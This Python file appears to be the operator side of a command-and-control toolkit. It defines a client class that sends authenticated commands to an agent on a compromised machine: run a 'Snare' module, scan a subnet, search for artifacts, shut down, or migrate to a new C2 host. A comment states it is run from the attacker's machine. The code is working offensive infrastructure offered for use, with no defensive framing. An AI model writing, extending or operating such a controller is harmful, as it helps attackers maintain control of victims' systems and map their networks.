import requests
import json
import time
class C2Controller:
    """
    A controller for interacting with the C2 agent.
    """

    def __init__(self, target_url, token, verify=True):
        self.target_url = target_url
        self.headers = {
            'Authorization': f'Bearer {token}',
            'Content-Type': 'application/json'
        }
        self.verify = verify

    def _send_command(self, endpoint, data=None):
        """Helper to send a command to the agent."""
        url = f"{self.target_url}{endpoint}"
        try:
            if data:
                response = requests.post(url, headers=self.headers, data=json.dumps(data), verify=self.verify)
            else:
                response = requests.post(url, headers=self.headers, verify=self.verify)

            response.raise_for_status()
            return response.json()
        except requests.exceptions.RequestException as e:
            print(f"[!] Error communicating with agent: {e}")
            return None

    def run_snare(self):
        """Commands the agent to run the Snare module."""
        return self._send_command('/commands/run_snare')

    def scan_network(self, subnet):
        """Commands the agent to scan a subnet."""
        return self._send_command('/commands/scan_network', {'subnet': subnet})

    def find_artifacts(self):
        """Commands the agent to find artifacts."""
        return self._send_command('/commands/find_artifacts')

    def shutdown(self):
        """Commands the agent to shut down."""
        return self._send_command('/c2/shutdown')
    def migrate_c2(self, new_host, new_port):
        """Commands the agent to migrate to a new C2 address."""
        return self._send_command('/c2/migrate', {'host': new_host, 'port': new_port})

if __name__ == '__main__':
    # Example usage:
    # This would be run from the attacker's machine to control the agent.
    # The agent would need to be running on the target machine.
    controller = C2Controller('https://127.0.0.1:8888', 'super-secret-dynamic-token', verify=False)

    # print("[*] Shutting down agent...")
    # shutdown_status = controller.shutdown()
    # print(json.dumps(shutdown_status, indent=4))
    # For a self-signed cert, you would use verify=False or provide a path to the cert.
    controller = C2Controller('https://127.0.0.1:8888', 'super-secret-dynamic-token', verify=False)

    # print("[*] Running Snare...")
    # snare_results = controller.run_snare()
    # print(json.dumps(snare_results, indent=4))

    # print("\n[*] Scanning network...")
    # scan_results = controller.scan_network('192.168.1.0/24')
    # print(json.dumps(scan_results, indent=4))

    # print("\n[*] Migrating C2...")
    # migration_status = controller.migrate_c2('127.0.0.1', 9999)
    # print(json.dumps(migration_status, indent=4))
    pass
